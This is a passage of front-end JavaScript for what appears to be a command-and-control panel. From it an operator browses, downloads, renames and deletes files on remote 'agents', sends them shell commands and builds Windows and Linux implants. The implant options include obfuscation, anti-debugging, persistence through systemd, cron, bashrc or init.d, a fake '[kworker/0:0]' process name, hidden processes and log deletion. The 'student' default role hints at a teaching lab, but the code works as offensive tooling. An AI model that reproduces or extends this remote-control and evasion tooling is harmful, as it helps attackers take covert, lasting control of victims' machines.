            <div class="hostname">
                <span class="status status-${agent.status}"></span>
                ${escapeHtml(agent.hostname || 'Unknown')}
            </div>
            <div class="details">${agent.os_type} | ${agent.internal_ip}</div>
        </div>
    `).join('');
}

function selectFileAgent(agentId) {
    state.selectedAgent = agentId;
    state.currentPath = '/';
    updateFileAgents();
    listFiles('/');
}

function openFileManager(agentId) {
    navigateTo('files');
    selectFileAgent(agentId);
}

async function listFiles(path) {
    if (!state.selectedAgent) return;

    state.currentPath = path;
    updateBreadcrumb();

    const fileList = document.getElementById('file-list');
    fileList.innerHTML = '<p class="loading">Loading...</p>';

    try {
        const data = await api.post(`/files/${state.selectedAgent}/list`, { path });

        if (!data.success || !data.command_id) {
            fileList.innerHTML = `<p class="error">Error: Failed to queue file listing</p>`;
            return;
        }

        // Poll for the result
        const commandId = data.command_id;
        const maxAttempts = 30; // 30 attempts * 1 second = 30 second timeout
        let attempts = 0;

        const pollInterval = setInterval(async () => {
            attempts++;
            try {
                const result = await api.get(`/agents/commands/${commandId}/status`);

                if (result.status === 'completed' || result.status === 'error') {
                    clearInterval(pollInterval);

                    if (result.status === 'completed' && result.result) {
                        try {
                            const files = JSON.parse(result.result);
                            if (Array.isArray(files)) {
                                updateFileList(files);
                            } else {
                                fileList.innerHTML = `<pre>${escapeHtml(result.result)}</pre>`;
                            }
                        } catch (err) {
                            fileList.innerHTML = `<pre>${escapeHtml(result.result)}</pre>`;
                        }
                    } else {
                        fileList.innerHTML = `<p class="error">Error: ${escapeHtml(result.result || 'Command failed')}</p>`;
                    }
                } else if (attempts >= maxAttempts) {
                    clearInterval(pollInterval);
                    fileList.innerHTML = '<p class="error">Timeout waiting for file listing. Agent may be offline.</p>';
                }
            } catch (pollError) {
                clearInterval(pollInterval);
                fileList.innerHTML = `<p class="error">Error polling result: ${pollError.message}</p>`;
            }
        }, 1000);

    } catch (error) {
        fileList.innerHTML = `<p class="error">Error: ${error.message}</p>`;
    }
}

function updateFileList(files) {
    const fileList = document.getElementById('file-list');

    if (!files || files.length === 0) {
        fileList.innerHTML = '<p class="empty-folder">Folder is empty</p>';
        return;
    }

    // Sort: Directories first, then files
    files.sort((a, b) => {
        if (a.type === b.type) return a.name.localeCompare(b.name);
        return a.type === 'dir' ? -1 : 1;
    });

    fileList.innerHTML = files.map(file => {
        const icon = file.type === 'dir' ? 'fa-folder' : 'fa-file';
        const iconClass = file.type === 'dir' ? 'folder-icon' : 'file-icon';
        const fullPath = (state.currentPath === '/' ? '' : state.currentPath) + '/' + file.name;

        // Navigation on click for dirs
        const clickHandler = file.type === 'dir'
            ? `onclick="listFiles('${escapeHtml(fullPath)}'); event.stopPropagation()"`
            : `onclick="event.stopPropagation()"`;

        // Context menu on right click
        const contextHandler = `oncontextmenu="showFileContext(event, '${escapeHtml(file.name)}', '${file.type}', ${file.size})"`;

        return `
            <div class="file-item" ${clickHandler} ${contextHandler} title="${escapeHtml(file.name)}">
                <div class="file-icon-wrapper">
                    <i class="fas ${icon} ${iconClass}"></i>
                </div>
                <div class="file-name">${escapeHtml(file.name)}</div>
                <div class="file-size">${file.type === 'dir' ? '' : formatBytes(file.size)}</div>
            </div>
        `;
    }).join('');
}

// Global click to close context menu
document.addEventListener('click', () => {
    const menu = document.getElementById('file-context-menu');
    if (menu) menu.classList.remove('active');
});

// Context Menu Logic
let currentContextFile = null;

function showFileContext(e, name, type, size) {
    e.preventDefault();
    currentContextFile = { name, type, size };

    let menu = document.getElementById('file-context-menu');
    if (!menu) {
        menu = document.createElement('div');
        menu.id = 'file-context-menu';
        menu.className = 'context-menu';
        document.body.appendChild(menu);
    }

    // Dynamic content
    let extra = '';
    if (name.match(/\.(zip|tar|gz|7z|rar)$/i)) {
        extra += `<div class="context-menu-item" onclick="handleFileAction('extract')"><i class="fas fa-box-open"></i> Extract</div>`;
    }
    extra += `<div class="context-menu-item" onclick="handleFileAction('compress')"><i class="fas fa-file-archive"></i> Compress</div>`;

    menu.innerHTML = `
            <div class="context-menu-item" onclick="handleFileAction('download')"><i class="fas fa-download"></i> Download</div>
            <div class="context-menu-item" onclick="handleFileAction('rename')"><i class="fas fa-edit"></i> Rename</div>
            ${extra}
            <div class="context-menu-item danger" onclick="handleFileAction('delete')"><i class="fas fa-trash"></i> Delete</div>
            <div class="context-menu-divider"></div>
            <div class="context-menu-item" onclick="handleFileAction('info')"><i class="fas fa-info-circle"></i> Properties</div>
    `;

    menu.style.top = `${e.pageY}px`;
    menu.style.left = `${e.pageX}px`;
    menu.classList.add('active');
}

async function handleFileAction(action) {
    if (!currentContextFile || !state.selectedAgent) return;

    const fullPath = (state.currentPath === '/' ? '' : state.currentPath) + '/' + currentContextFile.name;

    switch (action) {
        case 'download':
            if (currentContextFile.type === 'dir') {
                showToast('Directory download not supported yet', 'info');
                return;
            }
            try {
                const res = await api.post(`/files/${state.selectedAgent}/download`, { path: fullPath });
                showToast(res.message, 'success');
            } catch (e) {
                showToast(e.message, 'error');
            }
            break;

        case 'rename':
            const newName = prompt('Enter new name:', currentContextFile.name);
            if (newName && newName !== currentContextFile.name) {
                const newPath = (state.currentPath === '/' ? '' : state.currentPath) + '/' + newName;
                try {
                    const res = await api.post(`/files/${state.selectedAgent}/rename`, {
                        old_path: fullPath,
                        new_path: newPath
                    });
                    showToast(res.message, 'success');
                    setTimeout(() => listFiles(state.currentPath), 1000);
                } catch (e) {
                    showToast(e.message, 'error');
                }
            }
            break;

        case 'compress':
            const fmt = prompt('Enter format (zip, tar, gztar):', 'zip');
            if (fmt) {
                try {
                    const res = await api.post(`/files/${state.selectedAgent}/compress`, { path: fullPath, format: fmt });
                    showToast(res.message, 'success');
                } catch (e) { showToast(e.message, 'error'); }
            }
            break;

        case 'extract':
            try {
                const res = await api.post(`/files/${state.selectedAgent}/extract`, { path: fullPath });
                showToast(res.message, 'success');
            } catch (e) { showToast(e.message, 'error'); }
            break;

        case 'delete':
            if (confirm(`Are you sure you want to delete ${currentContextFile.name}?`)) {
                try {
                    const res = await api.post(`/files/${state.selectedAgent}/delete`, { path: fullPath });
                    showToast(res.message, 'success');
                    setTimeout(() => listFiles(state.currentPath), 1000);
                } catch (e) {
                    showToast(e.message, 'error');
                }
            }
            break;

        case 'info':
            try {
                const res = await api.post(`/files/${state.selectedAgent}/info`, { path: fullPath });
                showToast(`Info request sent for ${currentContextFile.name}`, 'info');
            } catch (e) {
                const size = currentContextFile.type === 'dir' ? 'Directory' : formatBytes(currentContextFile.size);
                const type = currentContextFile.type === 'dir' ? 'Directory' : 'File';
                alert(`Name: ${currentContextFile.name}\nType: ${type}\nSize: ${size}\nPath: ${fullPath}`);
            }
            break;
    }
}

async function promptSearch() {
    if (!state.selectedAgent) {
        showToast('Select an agent first', 'error');
        return;
    }
    const pattern = prompt('Enter search pattern (e.g. *.txt):');
    if (pattern) {
        try {
            const res = await api.post(`/files/${state.selectedAgent}/search`, {
                pattern: pattern,
                path: state.currentPath
            });
            showToast(res.message, 'success');
        } catch (e) {
            showToast(e.message, 'error');
        }
    }
}

function formatBytes(bytes, decimals = 2) {
    if (bytes === 0) return '0 Bytes';
    const k = 1024;
    const dm = decimals < 0 ? 0 : decimals;
    const sizes = ['Bytes', 'KB', 'MB', 'GB', 'TB', 'PB', 'EB', 'ZB', 'YB'];
    const i = Math.floor(Math.log(bytes) / Math.log(k));
    return parseFloat((bytes / Math.pow(k, i)).toFixed(dm)) + ' ' + sizes[i];
}

function updateBreadcrumb() {
    const breadcrumb = document.getElementById('file-breadcrumb');
    const parts = state.currentPath.split('/').filter(p => p);

    let html = '<span onclick="listFiles(\'/\')">/</span>';
    let currentPath = '';

    parts.forEach((part, index) => {
        currentPath += '/' + part;
        html += `<span onclick="listFiles('${currentPath}')">${part}</span>`;
        if (index < parts.length - 1) {
            html += '<span>/</span>';
        }
    });

    breadcrumb.innerHTML = html;
}


// ========================
// Logs
// ========================
async function loadLogs(page = 0) {
    try {
        const limit = 50;
        const offset = page * limit;

        const actionType = document.getElementById('log-type-filter')?.value || '';
        const result = document.getElementById('log-result-filter')?.value || '';

        let url = `/logs?limit=${limit}&offset=${offset}`;
        if (actionType) url += `&action_type=${actionType}`;
        if (result) url += `&result=${result}`;

        const data = await api.get(url);

        const tbody = document.getElementById('logs-tbody');
        tbody.innerHTML = data.logs.map(log => `
            <tr>
                <td>${formatTime(log.timestamp)}</td>
                <td><span class="badge">${log.action_type || '-'}</span></td>
                <td>${escapeHtml(log.action || '-')}</td>
                <td>${log.agent_id || '-'}</td>
                <td>${log.user_id || '-'}</td>
                <td>
                    <span class="status status-${log.result === 'success' ? 'online' : 'offline'}">
                        ${log.result || '-'}
                    </span>
                </td>
                <td>${log.ip_address || '-'}</td>
            </tr>
        `).join('');

        // Update activity list on dashboard
        updateActivityList(data.logs.slice(0, 10));

    } catch (error) {
        console.error('Failed to load logs:', error);
    }
}

function getActivityIcon(actionType) {
    const map = {
        'connection': { icon: 'fa-plug', cls: 'connection' },
        'command': { icon: 'fa-terminal', cls: 'command' },
        'login': { icon: 'fa-sign-in-alt', cls: 'login' },
        'file_download': { icon: 'fa-download', cls: 'file' },
        'file_upload': { icon: 'fa-upload', cls: 'file' },
        'payload_generate': { icon: 'fa-cogs', cls: 'payload' },
    };
    return map[actionType] || { icon: 'fa-bolt', cls: 'command' };
}

function relativeTime(timestamp) {
    if (!timestamp) return '';
    const now = Date.now();
    const then = new Date(timestamp).getTime();
    const diff = Math.floor((now - then) / 1000);
    if (diff < 10) return 'just now';
    if (diff < 60) return `${diff}s ago`;
    if (diff < 3600) return `${Math.floor(diff / 60)}m ago`;
    if (diff < 86400) return `${Math.floor(diff / 3600)}h ago`;
    return `${Math.floor(diff / 86400)}d ago`;
}

function updateActivityList(logs) {
    const container = document.getElementById('activity-list');

    if (!logs || logs.length === 0) {
        container.innerHTML = '<p class="no-activity">No recent activity</p>';
        return;
    }

    container.innerHTML = logs.map(log => {
        const { icon, cls } = getActivityIcon(log.action_type);
        const typeClass = `type-${cls}`;
        const resultBadge = log.result === 'failure'
            ? '<span style="color:var(--danger);font-size:0.75rem;"> ✕</span>'
            : '';

        return `
            <div class="activity-item ${typeClass}">
                <div class="activity-icon ${cls}">
                    <i class="fas ${icon}"></i>
                </div>
                <div class="activity-content">
                    <div class="activity-text">${escapeHtml(log.action || 'Unknown action')}${resultBadge}</div>
                    <div class="activity-meta">
                        ${log.agent_name ? '<i class="fas fa-desktop" style="margin-right:3px"></i>' + escapeHtml(log.agent_name) + ' · ' : ''}
                        ${relativeTime(log.timestamp)}
                    </div>
                </div>
            </div>
        `;
    }).join('');
}

function exportLogs(format) {
    const actionType = document.getElementById('log-type-filter')?.value || '';
    const result = document.getElementById('log-result-filter')?.value || '';

    let url = `${API_BASE}/logs/export?format=${format}`;
    if (actionType) url += `&action_type=${actionType}`;
    if (result) url += `&result=${result}`;

    // Open download link
    const a = document.createElement('a');
    a.href = url;
    a.download = `logs.${format}`;

    // Add auth header via fetch
    fetch(url, {
        headers: { 'Authorization': `Bearer ${state.token}` }
    })
        .then(response => response.blob())
        .then(blob => {
            const objectUrl = URL.createObjectURL(blob);
            a.href = objectUrl;
            a.click();
            URL.revokeObjectURL(objectUrl);
        });
}

// ========================
// Stats
// ========================
function animateStatValue(elementId, newValue) {
    const el = document.getElementById(elementId);
    if (!el) return;
    const old = parseInt(el.textContent) || 0;
    const target = parseInt(newValue) || 0;
    if (old === target) return;

    el.classList.add('counting');
    const duration = 400;
    const start = performance.now();

    function step(now) {
        const progress = Math.min((now - start) / duration, 1);
        const eased = 1 - Math.pow(1 - progress, 3);
        el.textContent = Math.round(old + (target - old) * eased);
        if (progress < 1) {
            requestAnimationFrame(step);
        } else {
            el.textContent = target;
            setTimeout(() => el.classList.remove('counting'), 100);
        }
    }
    requestAnimationFrame(step);
}

async function loadStats() {
    try {
        const data = await api.get('/stats');

        animateStatValue('stat-online', data.stats.online_agents);
        animateStatValue('stat-total', data.stats.total_agents);
        animateStatValue('stat-offline', data.stats.offline_agents);
        if (data.stats.commands_today !== undefined) {
            animateStatValue('stat-commands', data.stats.commands_today);
        }

    } catch (error) {
        console.error('Failed to load stats:', error);
    }
}

// ========================
// Modal
// ========================
function openModal(title, content) {
    document.getElementById('modal-title').textContent = title;
    document.getElementById('modal-body').innerHTML = content;
    document.getElementById('modal').classList.add('active');
}

function closeModal() {
    document.getElementById('modal').classList.remove('active');
}

// Close modals on click outside or ESC key
document.addEventListener('click', function (e) {
    const modal = document.getElementById('modal');
    const agentModal = document.getElementById('agent-modal');

    if (e.target === modal) {
        closeModal();
    }
    if (e.target === agentModal) {
        closeAgentModal();
    }
});

document.addEventListener('keydown', function (e) {
    if (e.key === 'Escape') {
        closeModal();
        closeAgentModal();
    }
});

// ========================
// Toast Notifications
// ========================
function showToast(message, type = 'info') {
    const container = document.getElementById('toast-container');

    const toast = document.createElement('div');
    toast.className = `toast ${type}`;

    const icons = {
        success: 'fa-check-circle',
        error: 'fa-times-circle',
        warning: 'fa-exclamation-triangle',
        info: 'fa-info-circle'
    };

    toast.innerHTML = `
        <i class="fas ${icons[type]}"></i>
        <span>${escapeHtml(message)}</span>
    `;

    container.appendChild(toast);

    setTimeout(() => {
        toast.classList.add('fade-out');
        toast.addEventListener('animationend', () => toast.remove());
    }, 4000);
}

// ========================
// Utility Functions
// ========================
function escapeHtml(str) {
    if (!str) return '';
    const div = document.createElement('div');
    div.textContent = str;
    return div.innerHTML;
}

function formatTime(timestamp) {
    if (!timestamp) return '-';

    const date = new Date(timestamp);
    const now = new Date();
    const diff = now - date;

    if (diff < 60000) return 'Just now';
    if (diff < 3600000) return `${Math.floor(diff / 60000)}m ago`;
    if (diff < 86400000) return `${Math.floor(diff / 3600000)}h ago`;

    return date.toLocaleDateString();
}

// ========================
// Event Listeners
// ========================
document.addEventListener('DOMContentLoaded', () => {
    // Login form
    document.getElementById('login-form').addEventListener('submit', (e) => {
        e.preventDefault();
        const username = document.getElementById('username').value;
        const password = document.getElementById('password').value;
        const rememberMe = document.getElementById('remember-me').checked;
        login(username, password, rememberMe);
    });

    // Registration form
    document.getElementById('register-form').addEventListener('submit', (e) => {
        e.preventDefault();
        const username = document.getElementById('reg-username').value;
        const email = document.getElementById('reg-email').value;
        const password = document.getElementById('reg-password').value;
        const confirm = document.getElementById('reg-confirm').value;
        const role = document.getElementById('reg-role').value;

        // Validate passwords match
        if (password !== confirm) {
            showRegisterError('Passwords do not match');
            return;
        }

        register(username, email, password, role);
    });

    // Auth mode toggle buttons
    document.getElementById('toggle-login').addEventListener('click', () => {
        toggleAuthMode('login');
    });

    document.getElementById('toggle-register').addEventListener('click', () => {
        toggleAuthMode('register');
    });

    // Forgot Password link
    document.getElementById('forgot-password-link').addEventListener('click', (e) => {
        e.preventDefault();
        showForgotPasswordForm();
    });

    // Forgot Password form
    document.getElementById('forgot-password-form').addEventListener('submit', (e) => {
        e.preventDefault();
        const email = document.getElementById('forgot-email').value;
        requestPasswordReset(email);
    });

    // Reset Password form
    document.getElementById('reset-password-form').addEventListener('submit', (e) => {
        e.preventDefault();
        const token = document.getElementById('reset-token').value;
        const newPassword = document.getElementById('new-password').value;
        const confirmPassword = document.getElementById('confirm-new-password').value;

        if (newPassword !== confirmPassword) {
            document.getElementById('reset-error').textContent = 'Passwords do not match';
            document.getElementById('reset-error').style.display = 'block';
            return;
        }

        resetPassword(token, newPassword);
    });

    // Back to login links
    document.getElementById('back-to-login-1').addEventListener('click', (e) => {
        e.preventDefault();
        backToLogin();
    });

    document.getElementById('back-to-login-2').addEventListener('click', (e) => {
        e.preventDefault();
        backToLogin();
    });

    // Logout button
    document.getElementById('logout-btn').addEventListener('click', logout);

    // Navigation
    setupNavigation();


    // Terminal input
    const terminalInput = document.getElementById('terminal-input');
    terminalInput.addEventListener('keydown', (e) => {
        if (e.key === 'Enter') {
            sendCommand(terminalInput.value);
            terminalInput.value = '';
        } else if (e.key === 'ArrowUp') {
            e.preventDefault();
            if (state.historyIndex > 0) {
                state.historyIndex--;
                terminalInput.value = state.commandHistory[state.historyIndex] || '';
            }
        } else if (e.key === 'ArrowDown') {
            e.preventDefault();
            if (state.historyIndex < state.commandHistory.length - 1) {
                state.historyIndex++;
                terminalInput.value = state.commandHistory[state.historyIndex] || '';
            } else {
                state.historyIndex = state.commandHistory.length;
                terminalInput.value = '';
            }
        }
    });

    document.getElementById('send-cmd').addEventListener('click', () => {
        sendCommand(terminalInput.value);
        terminalInput.value = '';
    });

    // Quick commands
    document.querySelectorAll('.quick-cmd').forEach(btn => {
        btn.addEventListener('click', () => {
            const cmd = btn.dataset.cmd;
            if (state.selectedAgent) {
                sendCommand(cmd);
            }
        });
    });

    // Close modal on outside click
    document.getElementById('modal').addEventListener('click', (e) => {
        if (e.target.id === 'modal') {
            closeModal();
        }
    });

    // Log filters
    document.getElementById('log-type-filter')?.addEventListener('change', () => loadLogs());
    document.getElementById('log-result-filter')?.addEventListener('change', () => loadLogs());

    // Agent filters
    document.getElementById('agent-search')?.addEventListener('input', filterAgents);
    document.getElementById('filter-status')?.addEventListener('change', filterAgents);
    document.getElementById('filter-os')?.addEventListener('change', filterAgents);
    document.getElementById('filter-date-from')?.addEventListener('change', filterAgents);
    document.getElementById('filter-date-to')?.addEventListener('change', filterAgents);

    // Check if already logged in
    if (state.token) {
        showApp();
        initializeApp();
    }
});

function filterAgents() {
    const search = document.getElementById('agent-search')?.value.toLowerCase() || '';
    const status = document.getElementById('filter-status')?.value || '';
    const os = document.getElementById('filter-os')?.value || '';
    const dateFrom = document.getElementById('filter-date-from')?.value || '';
    const dateTo = document.getElementById('filter-date-to')?.value || '';

    const rows = document.querySelectorAll('#agents-full-tbody tr');

    rows.forEach(row => {
        const text = row.textContent.toLowerCase();
        const matchSearch = !search || text.includes(search);
        const matchStatus = !status || row.querySelector('.status')?.textContent.toLowerCase().includes(status);
        const matchOs = !os || text.includes(os);

        // Date range filter (first seen column)
        let matchDate = true;
        if (dateFrom || dateTo) {
            const cells = row.querySelectorAll('td');
            // First seen is typically the 9th column (index 8)
            const firstSeenCell = cells[8];
            if (firstSeenCell) {
                const firstSeenText = firstSeenCell.textContent.trim();
                // Try to parse the date (format: "Feb 02, 2026" or similar)
                const cellDate = new Date(firstSeenText);
                if (!isNaN(cellDate)) {
                    if (dateFrom) {
                        const fromDate = new Date(dateFrom);
                        if (cellDate < fromDate) matchDate = false;
                    }
                    if (dateTo) {
                        const toDate = new Date(dateTo);
                        toDate.setHours(23, 59, 59, 999); // End of day
                        if (cellDate > toDate) matchDate = false;
                    }
                }
            }
        }

        row.style.display = matchSearch && matchStatus && matchOs && matchDate ? '' : 'none';
    });
}

function clearAgentFilters() {
    const search = document.getElementById('agent-search');
    const status = document.getElementById('filter-status');
    const os = document.getElementById('filter-os');
    const dateFrom = document.getElementById('filter-date-from');
    const dateTo = document.getElementById('filter-date-to');

    if (search) search.value = '';
    if (status) status.value = '';
    if (os) os.value = '';
    if (dateFrom) dateFrom.value = '';
    if (dateTo) dateTo.value = '';

    filterAgents();
}

// Global error handler
window.onerror = function (message, source, lineno, colno, error) {
    console.error('Global error:', message, source, lineno);
};

// ========================
// Logs
// ========================
async function fetchLogs() {
    const type = document.getElementById('log-type-filter')?.value;
    const result = document.getElementById('log-result-filter')?.value;

    // Build query params
    const params = new URLSearchParams();
    if (type) params.append('type', type);

    try {
        const data = await api.get(`/logs?${params.toString()}`);
        renderLogs(data.logs);
    } catch (error) {
        showToast(error.message, 'error');
    }
}

function renderLogs(logs) {
    const tbody = document.getElementById('logs-tbody');
    if (!tbody) return;

    if (!logs || logs.length === 0) {
        tbody.innerHTML = '<tr><td colspan="7" class="text-center">No logs found</td></tr>';
        return;
    }

    tbody.innerHTML = logs.map(log => {
        const date = new Date(log.timestamp).toLocaleString();
        let statusClass = 'success';
        if (log.result === 'failure' || log.result === 'error') statusClass = 'error';
        if (log.result === 'pending') statusClass = 'warning';

        return `
            <tr>
                <td>${date}</td>
                <td><span class="badge badge-outline">${escapeHtml(log.action_type || '')}</span></td>
                <td>${escapeHtml(log.action || '')}</td>
                <td>${escapeHtml(log.agent_name || 'System')}</td>
                <td>${escapeHtml(log.username || '-')}</td>
                <td><span class="status-text ${statusClass}">${escapeHtml(log.result || '-')}</span></td>
                <td>${escapeHtml(log.ip_address || '-')}</td>
            </tr>
        `;
    }).join('');
}

// ========================
// Payload Generator
// ========================
function initPayloadGenerator() {
    ['windows', 'linux'].forEach(platform => {
        const form = document.getElementById(`form-${platform}`);
        if (form) {
            form.addEventListener('submit', (e) => handlePayloadGeneration(e, platform));

            // Auto-fill IP if available
            const serverInput = form.querySelector('input[name="server"]');
            if (serverInput && !serverInput.value) {
                serverInput.value = window.location.hostname;
            }
        }
    });

    // Android generator is disabled for now
    const androidForm = document.getElementById('form-android');
    if (androidForm) {
        androidForm.addEventListener('submit', (e) => {
            e.preventDefault();
            showToast('Android payload generation is disabled for now.', 'info');
        });
    }
}

async function readPayloadError(response) {
    const contentType = response.headers.get('content-type') || '';
    let message = `Generation failed (${response.status} ${response.statusText})`;

    try {
        if (contentType.includes('application/json')) {
            const data = await response.json();
            if (data?.details) {
                if (data?.error) return `${data.error}: ${data.details}`;
                if (data?.message) return `${data.message}: ${data.details}`;
                return data.details;
            }
            if (data?.error) return data.error;
            if (data?.message) return data.message;
        } else {
            const text = await response.text();
            if (text) {
                const trimmed = text.trim().toLowerCase();
                if (trimmed.startsWith('<!doctype') || trimmed.startsWith('<html')) {
                    return `Server returned an HTML error page (${response.status}). Check server logs for details.`;
                }
                return text;
            }
        }
    } catch (e) {
        // Fall back to default message
    }

    return message;
}

async function handlePayloadGeneration(e, platform) {
    e.preventDefault();
    const form = e.target;
    const btn = form.querySelector('button');
    const originalText = btn.innerHTML;

    // UI Loading state
    btn.disabled = true;
    btn.innerHTML = '<i class="fas fa-spinner fa-spin"></i> Generating...';

    const formData = new FormData(form);

    // Convert Icon to Base64 if present
    const iconFile = formData.get('icon');
    let iconData = null;

    if (iconFile && iconFile.size > 0) {
        try {
            iconData = await new Promise((resolve, reject) => {
                const reader = new FileReader();
                reader.onload = (e) => resolve(e.target.result);
                reader.onerror = (e) => reject(e);
                reader.readAsDataURL(iconFile);
            });
        } catch (err) {
            console.error("Icon reading failed:", err);
            showToast("Failed to read icon file", "error");
            btn.disabled = false;
            btn.innerHTML = originalText;
            return;
        }
    }

    const data = {
        platform: platform,
        server: formData.get('server'),
        port: parseInt(formData.get('port')),
        protocol: formData.get('protocol'),
        persistence: formData.get('persistence') === 'on',
        obfuscate: formData.get('obfuscate') === 'on',
        auto_reconnect: parseInt(formData.get('auto_reconnect') || 0),
        encryption: formData.get('encryption') === 'on',
        anti_debug: formData.get('anti_debug') === 'on',
        app_name: formData.get('app_name'),
        package_name: formData.get('package_name'),
        icon_data: iconData,
        // Linux-specific fields
        architecture: formData.get('architecture') || 'x64',
        binary_type: formData.get('binary_type') || 'static',
        process_name: formData.get('process_name') || '[kworker/0:0]',
        hidden_process: formData.get('hidden_process') === 'on',
        delete_logs: formData.get('delete_logs') === 'on',
        persistence_methods: []
    };

    // Collect persistence methods for Linux
    if (platform === 'linux') {
        if (formData.get('persist_systemd') === 'on') data.persistence_methods.push('systemd');
        if (formData.get('persist_cron') === 'on') data.persistence_methods.push('cron');
        if (formData.get('persist_bashrc') === 'on') data.persistence_methods.push('bashrc');
        if (formData.get('persist_initd') === 'on') data.persistence_methods.push('initd');
        // If any persistence method is selected, enable persistence
        data.persistence = data.persistence_methods.length > 0;
    }

    try {
        const token = localStorage.getItem('c2_token');
        const url = `${API_BASE}/payload/generate`;

        const response = await fetch(url, {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json',
                'Authorization': `Bearer ${token}`
            },
            body: JSON.stringify(data)
        });

        if (!response.ok) {
            const errorMessage = await readPayloadError(response);
            throw new Error(errorMessage);
        }

        // Handle file download
        const blob = await response.blob();

        // Extract filename from header or fallback
        const disposition = response.headers.get('Content-Disposition');
        let filename = `agent_${platform}`;
        if (disposition && disposition.indexOf('filename=') !== -1) {
            const match = disposition.match(/filename="?([^"]+)"?/);
            if (match && match[1]) filename = match[1];
        } else {
            // Fallback
            if (platform === 'windows') filename += '.exe';
            if (platform === 'linux') filename += '.bin';
            if (platform === 'android') filename += '.json';
        }

        const urlBlob = window.URL.createObjectURL(blob);
        const a = document.createElement('a');
        a.style.display = 'none';
        a.href = urlBlob;
        a.download = filename || `agent_payload_${platform}`;
        document.body.appendChild(a);
        a.click();

        // Wait 2 seconds before cleanup to ensure Chrome registers the filename properly
        setTimeout(() => {
            document.body.removeChild(a);
            window.URL.revokeObjectURL(urlBlob);
        }, 2000);

        showToast(`${platform.charAt(0).toUpperCase() + platform.slice(1)} payload generated!`, 'success');

    } catch (error) {
        console.error(error);
        showToast(error.message, 'error');
    } finally {
        btn.disabled = false;
        btn.innerHTML = originalText;
    }
}

function exportLogs(format) {
    const token = localStorage.getItem('c2_token');
    const url = `${API_BASE}/logs/export?format=${format}`;

    fetch(url, {
        headers: {
            'Authorization': `Bearer ${token}`
        }
    })
        .then(response => {
            if (!response.ok) throw new Error('Export failed');
            return response.blob();
        })
        .then(blob => {
            const url = window.URL.createObjectURL(blob);
            const a = document.createElement('a');
            a.style.display = 'none';
            a.href = url;
            a.download = `logs_export_${new Date().toISOString().split('T')[0]}.${format}`;
            document.body.appendChild(a);
            a.click();

            setTimeout(() => {
                document.body.removeChild(a);
                window.URL.revokeObjectURL(url);
            }, 2000);
        })
        .catch(err => showToast(err.message, 'error'));
}

// Attach event listeners for filters
document.getElementById('log-type-filter')?.addEventListener('change', fetchLogs);
document.getElementById('log-result-filter')?.addEventListener('change', fetchLogs);

// Initialize based on page
document.addEventListener('DOMContentLoaded', () => {
    initPayloadGenerator();

    // Change password form
    const pwdForm = document.getElementById('change-password-form');
    if (pwdForm) {
        pwdForm.addEventListener('submit', async (e) => {
            e.preventDefault();
            const current = document.getElementById('current-pwd').value;
            const newPwd = document.getElementById('new-pwd').value;
            const confirm = document.getElementById('confirm-pwd').value;
            const errEl = document.getElementById('pwd-error');
            const sucEl = document.getElementById('pwd-success');
            errEl.style.display = 'none';
            sucEl.style.display = 'none';

            if (newPwd !== confirm) {
                errEl.textContent = 'New passwords do not match';
                errEl.style.display = 'block';
                return;
            }

            try {
                const data = await api.post('/auth/change-password', {
                    current_password: current,
                    new_password: newPwd
                });
                sucEl.textContent = 'Password updated successfully';
                sucEl.style.display = 'block';
                pwdForm.reset();
                showToast('Password changed', 'success');
            } catch (err) {
                errEl.textContent = err.message || 'Failed to change password';
                errEl.style.display = 'block';
            }
        });
    }
});

// ========================
// Settings Page
// ========================
async function loadSettings() {
    try {
        const statsData = await api.get('/stats');
        const s = statsData.stats || {};
        document.getElementById('settings-host').textContent = window.location.hostname;
        document.getElementById('settings-port').textContent = window.location.port || '80';
        document.getElementById('settings-agents').textContent = s.online_agents || 0;

        if (s.uptime) {
            document.getElementById('settings-uptime').textContent = s.uptime;
        }
    } catch (e) { /* ignore */ }

    // Profile info
    if (state.user) {
        document.getElementById('settings-username').textContent = state.user.username || '-';
        document.getElementById('settings-email').textContent = state.user.email || '-';
        document.getElementById('settings-role').textContent = state.user.role || '-';
        document.getElementById('settings-created').textContent = state.user.created_at
            ? new Date(state.user.created_at).toLocaleDateString() : '-';
    }
}

// ========================
// User Management (Admin)
// ========================
async function loadUsers() {
    const tbody = document.getElementById('users-tbody');
    if (!tbody) return;

    tbody.innerHTML = '<tr><td colspan="8"><div class="skeleton skeleton-row"></div><div class="skeleton skeleton-row"></div><div class="skeleton skeleton-row"></div></td></tr>';

    try {
        const data = await api.get('/auth/users');
        const users = data.users || [];

        if (users.length === 0) {
            tbody.innerHTML = '<tr><td colspan="8" style="text-align:center;color:var(--text-muted)">No users found</td></tr>';
            return;
        }

        tbody.innerHTML = users.map(u => {
            const roleClass = u.role || 'student';
            const isActive = u.is_active !== false;
            const statusCls = isActive ? 'active' : 'disabled';
            const statusText = isActive ? 'Active' : 'Disabled';

            return `
                <tr>
                    <td>${u.id}</td>
                    <td><strong>${escapeHtml(u.username)}</strong></td>
                    <td>${escapeHtml(u.email || '-')}</td>
                    <td><span class="role-badge ${roleClass}">${escapeHtml(u.role || 'student')}</span></td>
                    <td><span class="status-badge ${statusCls}">${statusText}</span></td>
                    <td>${u.created_at ? new Date(u.created_at).toLocaleDateString() : '-'}</td>
                    <td>${u.last_login ? relativeTime(u.last_login) : 'Never'}</td>
                    <td>
                        <button class="btn btn-sm" onclick="toggleUserActive(${u.id}, ${!isActive})" title="${isActive ? 'Disable' : 'Enable'}">
                            <i class="fas ${isActive ? 'fa-ban' : 'fa-check'}"></i>
                        </button>
                        <button class="btn btn-sm btn-danger" onclick="deleteUserAdmin(${u.id})" title="Delete" ${u.username === 'admin' ? 'disabled' : ''}>
                            <i class="fas fa-trash"></i>
                        </button>
                    </td>
                </tr>
            `;
        }).join('');
    } catch (err) {
        tbody.innerHTML = `<tr><td colspan="8" style="text-align:center;color:var(--danger)">${escapeHtml(err.message)}</td></tr>`;
    }
}

async function toggleUserActive(userId, setActive) {
    try {
        await api.post(`/auth/users/${userId}/toggle-active`, { active: setActive });
        showToast(`User ${setActive ? 'enabled' : 'disabled'}`, 'success');
        loadUsers();
    } catch (err) {
        showToast(err.message, 'error');
    }
}

async function deleteUserAdmin(userId) {
    if (!confirm('Are you sure you want to delete this user?')) return;
    try {
        await api.delete(`/auth/users/${userId}`);
        showToast('User deleted', 'success');
        loadUsers();
    } catch (err) {
        showToast(err.message, 'error');
    }
}

// ========================
// Browser Notifications
// ========================
function notifyNewAgent(agent) {
    const hostname = agent.hostname || 'Unknown';
    const ip = agent.external_ip || agent.internal_ip || '';
